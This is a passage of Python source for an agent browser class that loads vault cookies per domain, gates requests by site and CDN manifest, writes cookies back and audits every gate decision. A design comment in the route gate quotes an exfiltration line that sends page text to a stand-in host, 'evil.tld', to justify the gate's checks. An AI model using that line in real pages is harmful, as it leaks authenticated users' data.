       headed Camoufox. Created via `_get_or_create_session(agent_id)`
       from `browse_page(keep_open=True)`; lives in
       `_active_browser_sessions` until explicit close or shutdown.

    Cookies for every domain in `domains` are loaded lazily from the
    encrypted vault (T3 `web_auth.py`) at `_open()` time. Two failure
    modes (raised at first navigate that touches a missing/expired
    domain — not at construction):

      AuthRequiredError — no cookies for a needed domain. User logs
        in via the Tauri WebView popup (T2) before this works.
      AuthExpiredError — cookies present but expired. Same fix.

    Domain restriction is enforced by a Playwright route handler on every
    headless context, seeing every request (redirects and XHR included), with
    `_check_domain` as a cheap pre-navigation agreement in front of it. **A
    headed session is ungated** and carries no route handler at all: a person
    is watching it, and a gate narrow enough to be one also blocks the
    identity providers a sign-in has to reach. What a headed session may
    *write* is unchanged — only cookies inside `_etld1s`.
    """

    def __init__(
        self,
        agent_id: str,
        domains: list[str] | None = None,
        *,
        headed: bool = False,
        domain: str | None = None,
        anonymous: bool = False,
    ):
        from dpc_client_core import web_auth

        self._agent_id = agent_id
        self._headed = headed
        # Carries no identity: opens without the agent's saved cookies and
        # writes none back. For the browse_page JS fallback, which is the
        # *unauthenticated* path — authenticated fetches go through use_auth.
        # Without this the fallback inherited the agent's whole login and ran
        # it as a second, concurrent browser against the same account.
        self._anonymous = anonymous
        # Normalize: accept either `domains=[...]` (new multi-domain) or
        # `domain="..."` (legacy single-domain). Both produce a list.
        if domain is not None and domains is None:
            domains = [domain]
        elif domain is not None and domains is not None:
            raise ValueError("AuthBrowser: pass `domains` or `domain`, not both")
        domains = domains or []
        self._domains = [d.lower() for d in domains]
        # Cleanliness of the *start*, kept apart from `_domains`, which is
        # the scope of the *write*. An unscoped session may go anywhere, so
        # it must arrive as nobody. A scoped one loads the vault jar for its
        # own scope and nothing else — see `_open`.
        self._start_clean = anonymous or not self._domains
        # `resolve_etld1` answers None for a public suffix (`com`), an
        # address or a bare label — none of which names a site. Dropping
        # them keeps the route gate fail-closed: a session left with an
        # empty `_etld1s` blocks every request rather than admitting all
        # of `.com` through `_domain_matches`.
        self._etld1s = {
            e for e in (web_auth.resolve_etld1(d) for d in self._domains)
            if e is not None
        }
        # Backward-compat single-domain alias used by ADR-028 callers.
        self._domain = self._domains[0] if self._domains else None
        self._etld1 = next(iter(self._etld1s), None)
        self._cookies_loaded = False
        self._cm = None
        self._browser = None
        self._context = None
        self._page = None
        self._domain_blocks = 0
        # Repeated gate decisions, folded by `_note_gate_event` and emitted
        # as one summary row each at close.
        self._gate_events: dict[tuple, dict] = {}
        self._disconnected = False
        # Why the last cookie snapshot was not written, so `browser_close`
        # can say it in the chat. None once one has been written.
        self._last_writeback_decline: Optional[str] = None
        # What each jar last heard from this session, as a fingerprint of
        # the snapshot that was written. The window probe asks every half
        # minute, and rewriting an unchanged jar would move
        # `authenticated_at` on nothing — a fresh-login stamp on every
        # tick (board THE-VAULT-STAMPS-A-FRESH-LOGIN-EVERY-TIME-THE-
        # BROWSER-CLOSES). Cleared never: a snapshot equal to the last
        # write has nothing to say whatever wrote the jar in between.
        self._written_jar_prints: dict[str, str] = {}
        # The last decline a periodic writeback reported, so a state that
        # persists across probes is audited once, on the change — the same
        # folding the gate trail gives a repeated decision.
        self._last_periodic_decline: Optional[str] = None
        self._last_refs: dict[str, dict] = {}
        # Scopes the `data-dpc-el` marks to one snapshot, so a mark left on an
        # element this walk no longer reaches cannot answer a current ref.
        self._snapshot_serial: int = 0
        self._executor: Optional["_PinnedThread"] = None
        self._late_results: list[dict] = []
        self._late_lock = threading.Lock()
        self._last_activity: float = time.monotonic()
        # When the window itself last did something. Kept apart from
        # `_last_activity`, which means "the agent called us" and is what
        # the window probe's `_touch=False` contract is written about; two
        # clocks also let the reaper name the one that ran out. 0.0 means
        # no page event yet, and is in the past of any monotonic reading.
        self._last_page_event: float = 0.0
        # Where this session was sent, as a plain string: the idle reaper
        # cannot read `self._page.url` from its own thread.
        self._last_known_url: str = ""
        # PIDs of the Camoufox/Firefox subprocess tree spawned by this
        # browser, captured at launch. Used only as a last-resort kill when
        # close() times out at shutdown (dead Playwright driver) — otherwise
        # the subprocess orphans and survives Python exit. See
        # _force_kill_process.
        self._browser_pids: set[int] = set()
        # The call that asked for this browser, for its process-registry entry:
        # read here because the launch runs on the session's own thread, which
        # does not inherit the dispatcher's context.
        from dpc_client_core.process_registry import SPAWN_ORIGIN
        self._spawn_origin = SPAWN_ORIGIN.get()
        # True while a `download()` call holds an `expect_download`, so the
        # file it is about to save is not also saved as unclaimed.
        self._download_claimed = False
        self._unclaimed_downloads = 0
        self._download_watched_pages: set[int] = set()
        self._last_response_content_type: str = ""

    def _get_executor(self) -> "_PinnedThread":
        """Lazy single-thread runner pinned to this AuthBrowser.

        Playwright sync API objects (Page, BrowserContext, Browser) are
        thread-affine — every call must come from the thread that owns
        the connection. The agent loop is async, so direct calls would
        cross threads via `asyncio.to_thread` (which uses the default
        pool and hands out arbitrary workers). Routing every sync call
        for one AuthBrowser through one dedicated thread keeps every
        Playwright op on the same thread for the lifetime of the
        session, eliminating the `cannot switch to a different thread`
        error surfaced in S155.

        See `_PinnedThread` for why this is not a ThreadPoolExecutor."""
        if self._executor is None:
            self._executor = _PinnedThread(f"camoufox-{self._agent_id}")
        return self._executor

    def _keep_late_result(self, rec: "_CallRecord", result: Any) -> None:
        """Called on the session thread when an abandoned call finishes."""
        with self._late_lock:
            self._late_results.append({
                "id": rec.id, "name": rec.name, "started": rec.started,
                "finished": time.time(), "result": result,
            })
            del self._late_results[:-_LATE_RESULTS_KEPT]

    def _take_late_notice(self) -> str:
        """Report, once, calls that finished after their waiter had gone.
        A collect's list is rendered as its first window so the work is not
        lost; any other result is summarised."""
        with self._late_lock:
            kept, self._late_results = self._late_results, []
        parts = []
        for k in kept:
            line = (
                f"the previous {k['name']} (call {k['id']}, started "
                f"{time.strftime('%H:%M', time.localtime(k['started']))}) "
                f"finished late at {_hms(k['finished'])} with "
                f"{_summarise_late(k['result'])}; result available"
            )
            res = k["result"]
            if isinstance(res, dict) and res.get("items"):
                items = res["items"]
                lines, nxt = _collect_window(items, 0, COLLECT_LIMIT_DEFAULT, 6000)
                line += (
                    f" (first {nxt} of {len(items)} items below; the full list "
                    "is not stored, repeat browser_collect for the rest)\n"
                    + "\n".join(lines)
                )
            parts.append("⚠️ " + line)
        return "\n".join(parts)

    def _shutdown_executor(self) -> None:
        if self._executor is not None:
            try:
                self._executor.shutdown()
            except Exception:
                pass
            self._executor = None

    @staticmethod
    def _snapshot_child_pids() -> set[int]:
        """PIDs of the current process's descendants, for launch diffing."""
        try:
            import psutil
            return {c.pid for c in psutil.Process().children(recursive=True)}
        except Exception:
            return set()

    def _capture_browser_pids(self, before: set[int]) -> None:
        """Record the subprocess tree that appeared while Camoufox launched
        (Playwright driver + Firefox), for last-resort kill on shutdown."""
        try:
            after = self._snapshot_child_pids()
            self._browser_pids = after - before
            if self._browser_pids:
                log.debug(
                    "tracked Camoufox pids (agent=%s): %s",
                    self._agent_id, sorted(self._browser_pids),
                )
        except Exception as e:
            log.debug("browser pid capture failed (agent=%s): %s", self._agent_id, e)

    def _register_browser_pids(self) -> None:
        """Enter the launched browser in the process registry as the `browser`
        subsystem (ADR-046 point 5): each captured process whose parent is the
        backend, which is the Playwright driver the browser runs under, so the
        sampler's walk of its tree counts the whole browser. A pid the registry
        already holds is another spawn's that landed in the same window."""
        if not self._browser_pids:
            return
        try:
            import psutil
            from dpc_client_core.process_registry import get_registry
        except Exception:
            return
        registry = get_registry()
        held = {e.pid for e in registry.open_entries()}
        backend = os.getpid()
        for pid in sorted(self._browser_pids - held):
            try:
                proc = psutil.Process(pid)
                if proc.ppid() != backend:
                    continue
            except Exception:
                continue
            try:
                command = proc.cmdline() or proc.name()
            except Exception:
                command = "camoufox"
            try:
                registry.register(
                    pid, launcher="browser", launcher_kind="subsystem", command=command,
                    origin=self._spawn_origin, log=log, detail=f"agent={self._agent_id}",
                )
            except Exception as e:
                log.warning(
                    "browser pid %s not entered in the process registry (agent=%s): %s",
                    pid, self._agent_id, e,
                )

    def _browser_entries(self) -> list:
        """This browser's open entries in the process registry."""
        try:
            from dpc_client_core.process_registry import get_registry
            return [
                e for e in get_registry().open_entries("subsystem")
                if e.launcher == "browser" and e.pid in self._browser_pids
            ]
        except Exception:
            return []

    def _note_browser_closed(self) -> None:
        """Announce the stop before it is sent, so the end reads
        `stopped`/`browser_closed` (or `backend_stop` once the backend stops)."""
        try:
            from dpc_client_core.process_registry import get_registry
            for entry in self._browser_entries():
                get_registry().note_stop_sent(entry.pid, "stopped", "browser_closed")
        except Exception as exc:
            log.debug("browser stop not announced (agent=%s): %s", self._agent_id, exc)

    def _end_browser_entries(self) -> None:
        """Close this browser's registry entries whose process is gone; one
        still running stays open for the backend's stop to find."""
        try:
            from dpc_client_core.process_registry import get_registry, probe_identity
            for entry in self._browser_entries():
                if probe_identity(entry.pid, entry.start_time) != "same":
                    get_registry().end(entry.pid)
        except Exception as exc:
            log.debug("browser entries not ended (agent=%s): %s", self._agent_id, exc)

    def _force_kill_process(self) -> None:
        """Kill the Camoufox/Firefox subprocess tree captured at launch.

        Last resort for shutdown only: when close() times out because the
        Playwright driver connection is dead, the graceful __exit__ never
        completes and the browser subprocess orphans, surviving Python exit
        and forcing the user to kill it by hand. Killing the captured tree
        (plus any content processes it spawned since) prevents the orphan and
        lets the stuck executor thread unwind. Best-effort and idempotent."""
        pids = self._browser_pids
        if not pids:
            return
        try:
            import psutil
        except Exception:
            return
        self._note_browser_closed()
        victims: list = []
        for pid in list(pids):
            try:
                proc = psutil.Process(pid)
                victims.append(proc)
                victims.extend(proc.children(recursive=True))
            except psutil.NoSuchProcess:
                continue
            except Exception:
                continue
        for proc in victims:
            try:
                proc.terminate()
            except Exception:
                pass
        try:
            _gone, alive = psutil.wait_procs(victims, timeout=2)
        except Exception:
            alive = victims
        for proc in alive:
            try:
                proc.kill()
            except Exception:
                pass
        if alive:
            # The kill returns before the process is gone; the registry entry
            # is closed only for a process that is.
            try:
                psutil.wait_procs(alive, timeout=2)
            except Exception:
                pass
        if victims:
            log.info(
                "Force-killed %d Camoufox subprocess(es) (agent=%s)",
                len(victims), self._agent_id,
            )
        self._end_browser_entries()
        self._browser_pids = set()

    def __enter__(self):
        self._open()
        return self

    def __exit__(self, exc_type, exc, tb):
        self.close()
        return False

    @property
    def domain(self) -> str | None:
        return self._domain

    @property
    def domains(self) -> list[str]:
        return list(self._domains)

    @property
    def headed(self) -> bool:
        return self._headed

    def start(self) -> None:
        """Explicit lifecycle entry — open the browser without context
        manager. Idempotent: no-op if already open. Used by the stateful
        session path where the caller does not own a `with` block."""
        if self._page is None:
            self._open()

    def _load_all_cookies(
        self,
        domains: Optional[list[str]] = None,
        skip_missing: bool = False,
    ) -> list[dict]:
        """Merge cookies for every configured domain. Raises
        AuthRequiredError / AuthExpiredError on first missing or expired
        domain so the caller can surface a re-login prompt for the
        specific eTLD+1 that needs attention.

        `domains` overrides `self._domains` — used by `_open()` to load
        a subset of domains. `skip_missing=True` swallows missing/expired
        vault entries, so a session opens on a site it has no cookies for
        and the person can sign in there; default `False` keeps the strict
        surface for any explicit single-domain call.
        """
        from dpc_client_core import web_auth

        target = domains if domains is not None else self._domains
        all_cookies: list[dict] = []
        for d in target:
            cookies = web_auth.load_cookies(self._agent_id, d)
            if cookies is None:
                if skip_missing:
                    log.debug("vault: no cookies for %s, skipping", d)
                    continue
                raise AuthRequiredError(
                    f"No cookies for {d} (agent={self._agent_id}) — re-login required"
                )
            filtered = web_auth.filter_expired(cookies)
            if not filtered:
                if skip_missing:
                    log.debug("vault: all cookies for %s expired, skipping", d)
                    continue
                raise AuthExpiredError(
                    f"Cookies for {d} expired (agent={self._agent_id}) — re-login required"
                )
            all_cookies.extend(filtered)
        self._cookies_loaded = True
        return all_cookies

    def _open(self) -> None:
        from camoufox.sync_api import Camoufox

        _require_camoufox_binary()
        before_pids = self._snapshot_child_pids()
        self._cm = Camoufox(headless=not self._headed, **_camoufox_launch_kwargs())
        self._browser = self._cm.__enter__()
        self._capture_browser_pids(before_pids)
        self._register_browser_pids()
        try:
            self._browser.on("disconnected", self._on_browser_disconnected)
        except Exception as e:
            log.debug(
                "attach disconnect listener failed (agent=%s): %s",
                self._agent_id, e,
            )

        # No `storage_state`, for any session: browser_state.json was a
        # second identity store, accumulating every cookie the agent had
        # ever collected across every site. A session's identity is exactly
        # the vault jar for its own scope, and a clean-start session has
        # none at all.
        #
        # `no_viewport` for a visible window only. Playwright pins a fixed
        # 1280x720 viewport unless told otherwise, so maximising the window
        # moved nothing: the page kept rendering into that rectangle in the
        # top-left corner and the rest of the frame stayed blank. A visible
        # window belongs to a person who resizes it, so the page has to
        # follow the frame; a headless one belongs to a measurement —
        # `browser_screenshot` and the page snapshots — which is only
        # comparable between runs while the page size cannot move.
        self._context = self._browser.new_context(
            **_new_context_kwargs(self._headed)
        )
        self._install_domain_route_handler()

        # skip_missing=True keeps the open path tolerant of a scope whose
        # vault entry is absent or expired: nothing else can cover the gap
        # now, so the re-login need surfaces at the first protected request
        # rather than failing a session that may never make one.
        if self._domains and not self._start_clean:
            self._inject_vault_cookies(
                domains=list(self._domains), skip_missing=True
            )

        # Every page, not just the first: a file can also start in a tab the
        # site opened.
        try:
            self._context.on("page", self._watch_for_unclaimed_downloads)
        except Exception as e:
            log.debug(
                "attach download capture to the context failed (agent=%s): %s",
                self._agent_id, e,
            )
        self._page = self._context.new_page()
        _attach_page_diagnostics(self._page, agent_id=self._agent_id)
        self._watch_for_unclaimed_downloads(self._page)
        _active_camoufox_browsers.add(self)

    def _inject_vault_cookies(
        self,
        domains: Optional[list[str]] = None,
        skip_missing: bool = False,
    ) -> None:
        self._context.add_cookies(
            _to_playwright_cookies(
                self._load_all_cookies(domains=domains, skip_missing=skip_missing)
            )
        )

    def _scope_cookies_by_etld1(self, cookies: list[dict]) -> dict[str, list[dict]]:
        """Group the in-scope cookies by their jar, in vault shape.

        Writes nothing: the one place that says which of a browser's
        cookies belong to this session's scope, so an ungated visible window
        cannot widen what a session stores."""
        if not self._etld1s or not cookies:
            return {}

        by_etld1: dict[str, list[dict]] = {}
        for c in cookies:
            raw = (c.get("domain") or "").lstrip(".").lower()
            if not raw:
                continue
            matched = None
            for allowed in self._etld1s:
                if raw == allowed or raw.endswith("." + allowed):
                    matched = allowed
                    break
            if matched is None:
                continue
            by_etld1.setdefault(matched, []).append(c)

        return {
            d: _from_playwright_cookies(items) for d, items in by_etld1.items()
        }

    def _sync_cookies_to_vault(
        self, cookies: list[dict], *, periodic: bool = False,
    ) -> _WritebackTally:
        """Write the session's in-scope cookies to the vault. Returns what
        the write did, in the terms the audit row carries: how many cookies
        landed, which jars refused, how many jars took them, and whether a
        session cookie is among what was written.

        The tally is counted here because this is the only place holding
        the cookies in vault shape; counting it again at the call site
        would mean asking the context for its cookies twice and could
        answer about a different snapshot than the one that was stored.

        This is how a sign-in the person performed in a visible window
        reaches the vault: they log in, the page sets its cookies, and the
        writeback after each navigate, at close and on the window probe
        copies the ones inside `_etld1s`. Nothing else is stored, and
        nothing is inferred from what appears.

        A jar refuses when the snapshot holds nothing sendable for it.
        `web_auth.save_cookies` owns that condition, because it is about the
        cookies and not about this session.

        A jar whose snapshot is exactly what this session last wrote to it
        is left alone, whatever the caller: the probe asks every half
        minute, and a rewrite of the same bytes would move
        `authenticated_at` on nothing. `periodic=True` — the probe's
        asking, never an agent call — additionally declines a snapshot
        that no longer carries the stored jar's own sendable names: the
        guest cookies a window holds before anyone signs in must not spend
        a login the window never loaded. That guard lives in
        `web_auth.save_cookies` with the vault's other refusals."""
        from dpc_client_core import web_auth

        written = 0
        jars = 0
        session_cookie = False
        refused: list[str] = []
        protected: list[str] = []
        unchanged = 0
        for domain, items in self._scope_cookies_by_etld1(cookies).items():
            print_ = _jar_fingerprint(items)
            if self._written_jar_prints.get(domain) == print_:
                unchanged += 1
                continue
            if web_auth.save_cookies(
                self._agent_id, domain, items,
                protect_stored_session=periodic,
            ):
                written += len(items)
                jars += 1
                session_cookie = session_cookie or any(
                    c.get("expires") is None for c in items
                )
                self._written_jar_prints[domain] = print_
            elif not web_auth.filter_expired(items):
                refused.append(domain)
            else:
                # Sendable snapshot, refused: with the flag set this is the
                # stored session's names gone missing from it, and the jar
                # that stayed is the fact the audit row should name.
                protected.append(domain)
        return _WritebackTally(
            written, refused, jars, session_cookie, unchanged, protected,
        )

    def _audit_cookie_writeback(self, result: str, **fields: Any) -> None:
        """One `cookie_writeback` row per writeback, taken or refused, so
        an empty audit means no writeback ran rather than none succeeded.
        `result` separates them: `ok` beside the refusals' `declined`.

        The row names no cookie and no host the scope does not already
        name: the page URL and the eTLD+1 `_audit_action` attaches are the
        two the refusal rows carry."""
        url = ""
        page = self._page
        if page is not None:
            try:
                url = page.url
            except Exception:
                pass
        self._audit_action("cookie_writeback", url, result, **fields)

    def _decline_cookie_writeback(
        self, reason: str, *, notify: bool = True, periodic: bool = False,
    ) -> None:
        """Record a snapshot that was not written, and leave the reason
        where `browser_close` can turn it into a sentence in the chat.

        `notify=False` keeps the audit row and drops the sentence, for the
        case the person already knows about: they closed the window.

        `periodic=True` folds and stays quiet: the probe asks every half
        minute, so a decline that persists across probes is one decision
        and is written once, on the change — the folding `_note_gate_event`
        gives the trail. The sentence is dropped too, because no tool
        answer is being built when nobody called anything, and the window
        still being open means nothing is lost yet."""
        if periodic:
            if reason == self._last_periodic_decline:
                log.debug(
                    "periodic cookie writeback declined again for agent=%s "
                    "(%s) — audited once already",
                    self._agent_id, reason,
                )
                return
            self._last_periodic_decline = reason
            notify = False
        if notify:
            self._last_writeback_decline = reason
        log.log(
            logging.DEBUG if not notify else logging.WARNING,
            "cookie writeback declined for agent=%s (%s) — the stored jar is "
            "left as it was",
            self._agent_id, reason,
        )
        self._audit_cookie_writeback("declined", reason=reason)

    def _persist_session_cookies(self, periodic: bool = False) -> str:
        """Copy this session's in-scope cookies into the vault. Returns the
        reason it took, written or not.

        Nothing about the page conditions this write, and a page test must
        not be put back: a marker search over HTML that is almost all inline
        script answers about the site's infrastructure, not about the page,
        and it declined a real sign-in every time it was asked.

        A window arriving with no session must still not write the site's
        guest cookies over a stored login, and three facts prevent that
        instead, none reachable from a page. A scoped window opens carrying
        the vault's own jar for its scope (see `_open`), so its snapshot
        already holds the login it might displace; `web_auth.save_cookies`
        refuses a snapshot with nothing sendable in it over a jar that has
        something, with `restore_previous_cookies` behind that; and the
        periodic writeback refuses to displace a stored jar with a snapshot
        that no longer carries its sendable names at all.

        `periodic=True` is the window probe's asking, not an agent call:
        same jars, same facts, and the two halves of the cadence hold — a
        jar this session already wrote unchanged is not rewritten, so
        `authenticated_at` moves only when the cookies did, and a decline
        that repeats across probes is said once. An exception in the
        writeback is the caller's to catch, and the probe does.

        browser_state.json is neither read (see `_open`) nor written any
        more — the file on disk is left alone, but nothing here maintains
        it."""
        if self._context is None:
            return "no_context"
        if self._anonymous or self._open_scope:
            # Carries no identity and owns no jar, so it has nothing to say.
            return "no_scope"
        try:
            tally = self._sync_cookies_to_vault(
                self._context.cookies(), periodic=periodic,
            )
        except Exception as e:
            if self._disconnected:
                log.debug(
                    "cookie writeback skipped for agent=%s "
                    "(browser closed mid-save): %s",
                    self._agent_id, e,
                )
            else:
                log.warning(
                    "cookie writeback failed for agent=%s: %s",
                    self._agent_id, e,
                )
            self._decline_cookie_writeback(
                "write_failed", notify=not self._disconnected, periodic=periodic,
            )
            return "write_failed"
        if tally.refused:
            reason = (
                "nothing_sendable_in_snapshot:" + ",".join(sorted(tally.refused))
            )
            self._decline_cookie_writeback(reason, periodic=periodic)
            return reason
        if tally.protected:
            reason = (
                "drops_the_stored_session:" + ",".join(sorted(tally.protected))
            )
            self._decline_cookie_writeback(reason, periodic=periodic)
            return reason
        if not tally.cookies:
            if tally.unchanged:
                # Every jar in scope holds what this session last wrote to
                # it: nothing to write, nothing lost, nothing to audit —
                # an empty row here would mean a writeback was attempted.
                return "unchanged"
            self._decline_cookie_writeback(
                "no_cookies_in_scope", periodic=periodic,
            )
            return "no_cookies_in_scope"
        self._audit_cookie_writeback(
            "ok",
            cookies_written=tally.cookies,
            jars=tally.jars,
            has_session_cookie=tally.session_cookie,
        )
        self._last_writeback_decline = None
        if periodic:
            self._last_periodic_decline = None
        return "written"

    def _install_domain_route_handler(self) -> None:
        """A headless context takes the route gate; a headed one takes events.

        An intercepted request is parked in Firefox until Python answers, and
        the sync Playwright API pumps its dispatcher only from inside an API
        call (`_sync_base.py::_sync`) — so an idle session answers nothing
        until the `sweep_closed_windows` probe re-enters Playwright, and the
        window advances one probe interval at a time. A visible window is
        ungated anyway, so it takes the same rows from an event instead.

        Returning early for an unscoped session left the one path where a
        browser carried the agent's saved cookies and answered to nobody.
        An open-scope session costs one Python callback per request, which
        is why `_domain_route_gate` answers that case first."""
        if self._context is None:
            return
        if self._headed:
            self._install_visible_window_trail()
            return
        self._context.route("**/*", self._domain_route_gate)

    def _install_visible_window_trail(self) -> None:
        """`request`, not `requestfinished`/`requestfailed`: the trail answers
        where the window went, and an outcome-based pair would fold both
        results under one `_note_gate_event` key, of which only the first is
        written. Outcomes are already logged by `_attach_page_diagnostics`."""
        if self._context is None:
            return
        try:
            self._context.on("request", self._note_visible_request)
        except Exception as e:
            log.debug(
                "attach visible-window trail failed (agent=%s): %s",
                self._agent_id, e,
            )

    def _note_visible_request(self, request) -> None:
        """The rows the gate wrote for a visible window, under the same two
        filters it applied first. Runs inside Playwright's dispatcher fiber,
        where a raise would land in its pump — so every read is guarded."""
        try:
            url = request.url
        except Exception:
            return
        if not url.startswith(("http://", "https://")):
            return
        # A person filling in a sign-in form is use, with the agent silent
        # throughout — and what counts as use is a different question from
        # what the scope filter below decides to audit. Stamped late rather
        # than at the request: the sync dispatcher runs only while a thread
        # is inside a Playwright call, which for a parked window is the
        # `sweep_closed_windows` probe.
        self._last_page_event = time.monotonic()
        if self._open_scope:
            return
        try:
            self._note_gate_event(
                self.GATE_ACTION_VISIBLE_PASSTHROUGH, url, "ok",
                site=self._etld1 or "", host=_url_host(url),
                method=_request_method(request),
                resource_type=_request_resource_type(request),
                initiator_of=request,
            )
        except Exception as e:
            log.debug("visible-window trail row failed (%s): %s", url, e)

    @property
    def _open_scope(self) -> bool:
        """No scope was asked for, so none is enforced — and in exchange the
        session carries no identity (`_start_clean`, set in `__init__`).

        Distinct from `_domains` non-empty with `_etld1s` empty, which is a
        scope that was asked for and could not be resolved: that one denies
        everything, because admitting `.com` is not what `domains=["com"]`
        was meant to say."""
        return not self._domains

    def _domain_route_gate(self, route) -> None:
        try:
            request = route.request
            url = request.url
        except Exception:
            # Unknown Route shape — fail-closed rather than let request through.
            try:
                route.abort()
            except Exception:
                pass
            return

        if self._open_scope or not url.startswith(("http://", "https://")):
            try:
                route.continue_()
            except Exception:
                pass
            return

        # An unresolved scope used to abort here, before the request was
        # read. It reached the same refusal either way — the loop below
        # cannot match an empty set and `_frame_site` cannot be found in
        # one — so the only thing the early exit bought was an audit row
        # with no method, kind or initiator on it. Falsifying the suite on
        # 2026-09-13 found nothing that could tell the two paths apart,
        # which is what an equivalent mutant looks like. Mike's call.
        host = _url_host(url)
        for allowed in self._etld1s:
            if _domain_matches(url, allowed):
                try:
                    route.continue_()
                except Exception:
                    pass
                return

        # A site's own bundle lives on CDN hosts the allowlist never names
        # (x.com boots from abs.twimg.com, ozon.ru styles from st.ozone.ru),
        # so a name-by-name list can only ever render sites partially. A
        # GET/HEAD *subresource* passes when both ends are constrained: the
        # initiating frame is inside the allowlist, and the host being
        # contacted is one this site's manifest names. Constraining only the
        # initiator would leave `new Image().src = "https://evil.tld/?d=" +
        # document.body.innerText` — a GET carries data out in its URL — and
        # `<script src>` running foreign code inside the authenticated origin.
        # Navigation is excluded explicitly rather than by method, because a
        # document request carries the current frame too.
        _method = ""
        _resource_type = ""
        try:
            _is_nav = (
                request.is_navigation_request()
                or request.resource_type == "document"
            )
            _method = request.method or ""
            _resource_type = request.resource_type or ""
            _method_ok = _method in ("GET", "HEAD")
            _frame = request.frame
            _frame_url = _frame.url if _frame is not None else ""
        except Exception:
            _is_nav, _method_ok, _frame_url = False, False, ""
        _frame_site = None
        if _frame_url.startswith(("http://", "https://")):
            _frame_site = next(
                (a for a in self._etld1s if _domain_matches(_frame_url, a)), None
            )
        if _method_ok and not _is_nav and _frame_site is not None:
            from dpc_client_core import web_auth

            if host in web_auth.cdn_manifest_hosts(_frame_site):
                self._on_subresource_passed(
                    url, host, site=_frame_site, initiator=_frame_url,
                    method=_method, resource_type=_resource_type,
                )
                try:
                    route.continue_()
                except Exception:
                    pass
                return
            self._on_subresource_unlisted(
                url, host, site=_frame_site, initiator=_frame_url,
                method=_method, resource_type=_resource_type,
            )
            try:
                route.abort()
            except Exception:
                pass
            return

        self._on_domain_blocked(
            url, host, site=_frame_site or self._etld1 or "",
            initiator=_frame_url,
            method=_method, resource_type=_resource_type,
        )
        try:
            route.abort()
        except Exception:
            pass

    # Audit actions the gate emits. A request refused as unlisted is a
    # candidate for the manifest; one refused outright is not, and telling
    # them apart in the log is the difference between "this site needs a
    # host" and "something tried to leave".
    GATE_ACTION_PASSTHROUGH = "subresource_passthrough"
    GATE_ACTION_UNLISTED = "subresource_blocked_unlisted"
    GATE_ACTION_BLOCKED = "domain_blocked"
    # A visible window enforces nothing, so its rows are not passthroughs
    # through a gate — they are the trail of where an ungated window went.
    GATE_ACTION_VISIBLE_PASSTHROUGH = "visible_window_passthrough"
    GATE_SUMMARY_SUFFIX = "_summary"

    def _note_gate_event(
        self, action: str, url: str, result: str, *,
        site: str, host: str, method: str, resource_type: str,
        initiator: str = "", initiator_of=None,
    ) -> bool:
        """Write the first of a repeating gate decision and count the rest.

        A page load repeats the same (site, host, method, kind) decision
        hundreds of times, and one synchronous file open per repeat buried
        the `domain_blocked` rows the audit exists for. The first occurrence
        is always written — a count that arrives at close is no substitute
        for knowing when a host first appeared — and the repeats are folded
        into one summary row by `_flush_gate_audit`. Returns True when this
        was the first occurrence.

        A repeat must reach its count having done as little as possible, so
        anything not in the key is read after the lookup. `initiator_of`
        takes the Playwright request and is asked for its frame URL only
        when a row is written; a caller already holding the string passes
        `initiator` instead."""
        key = (action, site, host, method, resource_type)
        rec = self._gate_events.get(key)
        if rec is not None:
            rec["count"] += 1
            return False
        if initiator_of is not None and not initiator:
            initiator = _request_initiator(initiator_of)
        self._gate_events[key] = {
            "action": action, "result": result, "site": site, "host": host,
            "method": method, "resource_type": resource_type,
            "url": url, "initiator": initiator, "count": 1,
        }
        self._audit_gate_row(
            action, url, result, site=site, dest_host=host,
            initiator=initiator, method=method, resource_type=resource_type,
            first_seen=True,
        )
        return True

    def _audit_gate_row(self, action: str, url: str, result: str, **fields) -> None:
        # Audit failure must never alter a request — the caller's decision is
        # already made by the time this runs.
        try:
            from dpc_client_core import web_auth
            web_auth.log_browser_action(
                agent_id=self._agent_id,
                domain=fields.get("dest_host") or "",
                action=action,
                url=url,
                result=result,
                **fields,
            )
        except Exception as exc:
            log.warning("audit emit failed (%s %s): %s", action, url, exc)

    def _flush_gate_audit(self) -> None:
        """One summary row per repeated decision, and the refusal counts
        the first-seen writes did not yet carry. Called from `close()`."""
        from dpc_client_core import web_auth

        _reason_of = {
            self.GATE_ACTION_UNLISTED: web_auth.REFUSAL_REASON_UNLISTED,
            self.GATE_ACTION_BLOCKED: web_auth.REFUSAL_REASON_BLOCKED,
        }
        pending, self._gate_events = self._gate_events, {}
        refusals: list[tuple] = []
        for rec in pending.values():
            repeats = rec["count"] - 1
            if repeats <= 0:
                continue
            self._audit_gate_row(
                rec["action"] + self.GATE_SUMMARY_SUFFIX,
                rec["url"], rec["result"],
                site=rec["site"], dest_host=rec["host"],
                initiator=rec["initiator"], method=rec["method"],
                resource_type=rec["resource_type"], count=rec["count"],
            )
            reason = _reason_of.get(rec["action"])
            if reason is not None and rec["site"] and rec["host"]:
                refusals.append(
                    (rec["site"], rec["host"], repeats, reason)
                )
        if refusals:
            try:
                web_auth.record_cdn_refusals(self._agent_id, refusals)
            except Exception as exc:
                log.warning("CDN refusal flush failed: %s", exc)

    def _on_subresource_passed(
        self, url: str, host: str, *, site: str = "", initiator: str = "",
        method: str = "", resource_type: str = "",
    ) -> None:
        # Allow-side mirror of `_on_domain_blocked`: the audit trail must be
        # able to answer "what did the gate let through", not only what it cut.
        # For a passthrough the security-relevant fact is who initiated it.
        self._note_gate_event(
            self.GATE_ACTION_PASSTHROUGH, url, "ok",
            site=site, host=host, initiator=initiator,
            method=method, resource_type=resource_type,
        )

    def _on_subresource_unlisted(
        self, url: str, host: str, *, site: str, initiator: str = "",
        method: str = "", resource_type: str = "",
    ) -> None:
        """Refused because the site's manifest does not name this host —
        and recorded so a human can later be asked about it.

        The record confers nothing. It is written to a different file from
        the manifest the gate reads, so the act of trying can never be the
        act of being allowed."""
        self._domain_blocks += 1
        first = self._note_gate_event(
            self.GATE_ACTION_UNLISTED, url, "denied",
            site=site, host=host, initiator=initiator,
            method=method, resource_type=resource_type,
        )
        if first:
            try:
                from dpc_client_core import web_auth
                web_auth.record_cdn_refusals(
                    self._agent_id,
                    [(site, host, 1, web_auth.REFUSAL_REASON_UNLISTED)],
                )
            except Exception as exc:
                log.warning("CDN refusal write failed (%s): %s", host, exc)

    def _on_domain_blocked(
        self, url: str, etld1: str, *, site: str = "", initiator: str = "",
        method: str = "", resource_type: str = "",
    ) -> None:
        """Refused outright — wrong method, a navigation, or a scope that
        resolved to nothing.

        Recorded too, and for the same reason as the manifest branch: a host
        refused here left no trace at all, so a site broken by this branch
        stayed broken with nothing for a human to act on. The refusal
        carries which branch made it, because promoting a host the
